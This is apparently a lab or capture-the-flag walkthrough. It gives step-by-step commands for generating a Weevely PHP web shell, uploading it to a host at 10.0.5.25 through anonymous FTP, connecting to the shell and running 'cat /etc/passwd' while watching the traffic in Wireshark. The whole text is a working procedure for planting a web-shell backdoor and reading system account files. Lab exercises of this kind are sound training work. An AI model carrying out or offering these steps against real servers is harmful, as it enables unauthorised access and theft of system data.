Generate a PHP Agent Using Weevely:

`weevely generate _YourPassword _~/_DirectoryLocation_/_FileName_.php` This makes your weevely php file that will be used to grab passwd in this case

use `ftp -i 10.0.5.25` to enter pippin, the credentials were `anonymous ` and there was no password

The next step was to use `cd upload` to enter the upload directory where you use `put _filename_.php` to put your weevely .php file into `http://10.0.5.25/upload`

finally you can use `weevely http://10.0.5.25/upload/_FileName_.php _YourPassword_` to enter your weevely session and execute `cat /etc/passwd` and have an obfuscated output in wireshark